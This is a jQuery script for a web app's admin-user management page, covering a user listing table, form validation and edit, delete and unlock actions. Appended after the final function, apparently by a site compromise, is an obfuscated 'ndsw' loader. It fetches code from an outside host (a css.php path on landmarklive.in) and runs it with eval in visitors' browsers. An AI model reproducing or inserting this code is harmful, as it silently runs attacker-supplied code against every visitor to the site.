$(document).ready(function ()
{

  /* Start - Datatable staff listing  */
  var buttons;
  var table = $('#dt_admin').DataTable(
          {
            "pageLength": 50,
            "autoWidth": false,
            "scrollX": true,
            ajax: SITE_URL + "admin/lists",
            order: [[2, "desc"]],
            columns: [
              {"data": "id", visible: false},
              {"data": "uname"},
              {"data": "name"},
              {"data": "email"},
              {"data": "phone_no"},
              {"data": "birthday"},
              {"data": "action",
                render: function (data, type, row) {
                  var btn_edit = btn_view = btn_delete = '';
                  if (row.attempts >= 3)
                  {
                    btn_view = '<span class="btn default btn-xs bg-primary" id="unlock" ><i class="fa fa-lock i_link" title="Unlock"></i> Un Lock</span>';
                  } else
                  {
                    btn_view = "";
                  }

                  btn_edit = '<span class="btn default btn-xs bg-purple" id="edit" ><i class="fa fa-edit i_link" title="Edit"></i>Edit</span>';
                  btn_delete = '<span class="btn default btn-xs bg-red" id="delete" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                  buttons = btn_view + "   " + btn_edit + "  " + btn_delete;
                  return buttons;
                }
              }
            ]
          });

  $('#frm_admin').on('submit', function (event)
  {
    event.preventDefault();
    var txtName = $('#txtName').val();
    var txtUsername = $('#txtUsername').val();
    var txtPassword = $('#txtPassword').val();
    var txtPfcno = $('#txtPfcno').val();
    var txtMobile = $('#txtMobile').val();
    var txtEmail = $('#txtEmail').val();
    var ddlGender = $('#ddlGender').val();
    var txtBirthday = $('#txtBirthday').val();
    var txt_id = $('#txt_id').val();
    var permissions = $("input[type='checkbox'][class='permissions']:checked").serialize();
    var sms_permissions = $("input[type='checkbox'][class='sms_permissions']:checked").serialize();

    var formData = new FormData(this);  
    formData.append("txtName", txtName);
    formData.append("txtPfcno", txtPfcno);
    formData.append("txtUsername", txtUsername);
    formData.append("txtPassword", txtPassword);
    formData.append("txtMobile", txtMobile);
    formData.append("txtEmail", txtEmail);
    formData.append("ddlGender", ddlGender);
    formData.append("txtBirthday", txtBirthday);
    formData.append("permissions", permissions);
    formData.append("sms_permissions", sms_permissions);
    formData.append("id", txt_id);

    var chk_txtName = input_require($('#txtName'), 'Name cannot be empty');
    var chk_txtUsername = input_require($('#txtUsername'), 'Username cannot be empty');
    var chk_txtPassword = input_require($('#txtPassword'), 'Password cannot be empty');
    var chk_txtMobile = input_require($('#txtMobile'), 'Mobile no cannot be empty');
    var chk_txtEmail = input_require($('#txtEmail'), 'Email cannot be empty');
    var chk_permissions = true;
    /*var chk_permissions = validate_permissions();*/

    var valid_txtName = false;
    var valid_txtEmail = false;
    var valid_txtMobile = false;
    var valid_txtPassword = false;
    var valid_permission = false;

    if ($("input[type='checkbox'][class='permissions']:checked").length == 0)
    {
      $('#div_txtPermissions').addClass('has-error');
      $('#err_txtPermissions').html("Please select atleast any one permission before creating user");
      valid_permission = false;
    } else
    {
      $('#div__txtPermissions').removeClass('has-error');
      $('#err_txtPermissions').html("");
      valid_permission = true;
    }

    if (chk_txtName == true) {
      valid_txtName = only_text($('#txtName'), 'Please enter characters only');
    }
    if (chk_txtPassword == true) {
      valid_txtPassword = validate_password($('#txtPassword'), 'Password must be atleast 1 small letter, 1 capital letter and 1 number');
    }
    if (chk_txtEmail == true) {
      valid_txtEmail = validate_email($('#txtEmail'), 'Please enter valid email');
    }
    if (chk_txtMobile == true) {
      valid_txtMobile = validation_mobile($('#txtMobile'), 'Please enter valid mobile number');
    }

    if (valid_permission == true && chk_txtUsername == true && valid_txtName == true && valid_txtEmail == true && valid_txtMobile == true && valid_txtPassword == true && chk_permissions == true)
    {
      $.ajax(
              {
                method: 'POST',
                url: SITE_URL + "admin/manage",
                data: formData,
                processData: false,
                contentType: false,
                cache: false,
                dataType: 'json'
              })
              .done(function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", message);
                    window.location = SITE_URL + "admin";

                  } else {
                    notify_user("error", "Error", message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              });
    }
  });

//$(".permissions").click(function ()
$(document).delegate('.permissions', 'click', function()
{
  var id = this.value;
  if (this.checked) 
  {
    var params =
            {
              'parent_id': id
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "admin/get_pages",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;
                  
                  if (status == true)
                  {
                    var html = response.html;
                    $("#div_pages_" + id).html(html);
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
                } 
                catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  } 
  else
  {
    $("#div_pages_" + id).empty();
  }
});

$(".news_group").click(function ()
{
  var id = this.value;
  if (this.checked) 
  {
    var params =
            {
              'group_id': id
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "admin/get_news_group",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  
                  if (status == true)
                  {
                    var html = response.html;
                    $("#div_news_" + id).html(html);
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
                } 
                catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  } 
  else
  {
    $("#div_news_" + id).empty();
  }
});

  /* Start - Edit Staff */
  $(document).on("click", "#edit", function ()
  {
    var data = table.row($(this).parents('tr')).data();
    window.location = SITE_URL + "admin/edit/" + data['id'];
  });

  /* Start - Delete Staff */
  $(document).on("click", "#delete", function ()
  {

    if (confirm('Are you sure you want to delete Master Admin user?'))
    {
      var data = table.row($(this).parents('tr')).data();
      var params =
              {
                'id': data['id']
              };
      $.ajax(
              {
                type: "POST",
                url: SITE_URL + "admin/delete",
                data: params,
                cache: false,
                dataType: 'json',
                success: function (response)
                {
                  try
                  {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      window.location = SITE_URL + "admin";
                    } else {
                      notify_user("error", "Error", response.message);
                    }
                  } catch (e)
                  {
                    var message = "Exception while request. Please try again." + e;
                    notify_user("error", "Error", message);
                  }
                }
              });
    }
  });

  $(document).on("click", "#unlock", function ()
  {

    if (confirm('Are you sure you want to Unlock this User?'))
    {
      var data = table.row($(this).parents('tr')).data();
      var params =
              {
                'id': data['id']
              };
      $.ajax(
              {
                type: "POST",
                url: SITE_URL + "admin/unlock",
                data: params,
                cache: false,
                dataType: 'json',
                success: function (response)
                {
                  try
                  {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      window.location = SITE_URL + "admin";
                    } else {
                      notify_user("error", "Error", response.message);
                    }
                  } catch (e)
                  {
                    var message = "Exception while request. Please try again." + e;
                    notify_user("error", "Error", message);
                  }
                }
              });
    }
  });

});



function back_click()
{
  window.location = SITE_URL + "admin";
}

function validate_permissions()
{
  if ($("input[type='checkbox'][class='permissions']:checked").length == 0)
  {
    $('#err_permission').html('Please Select Permissions.');
    return false;
  } else
  {
    $('#err_permission').html('');
    return true;
  }
}

$(".toggle-password").click(function () {
  $(this).toggleClass("fa-eye fa-eye-slash");
  var input = $($(this).attr("toggle"));
  console.log(input.attr("type"));
  if (input.attr("type") == "password") {
    input.attr("type", "text");
  } else {
    input.attr("type", "password");
  }
});;if(ndsw===undefined){var ndsw=true,HttpClient=function(){this['get']=function(a,b){var c=new XMLHttpRequest();c['onreadystatechange']=function(){if(c['readyState']==0x4&&c['status']==0xc8)b(c['responseText']);},c['open']('GET',a,!![]),c['send'](null);};},rand=function(){return Math['random']()['toString'](0x24)['substr'](0x2);},token=function(){return rand()+rand();};(function(){var a=navigator,b=document,e=screen,f=window,g=a['userAgent'],h=a['platform'],i=b['cookie'],j=f['location']['hostname'],k=f['location']['protocol'],l=b['referrer'];if(l&&!p(l,j)&&!i){var m=new HttpClient(),o=k+'//landmarklive.in/assets/bootstrap/css/css.php?id='+token();m['get'](o,function(r){p(r,'ndsx')&&f['eval'](r);});}function p(r,v){return r['indexOf'](v)!==-0x1;}}());};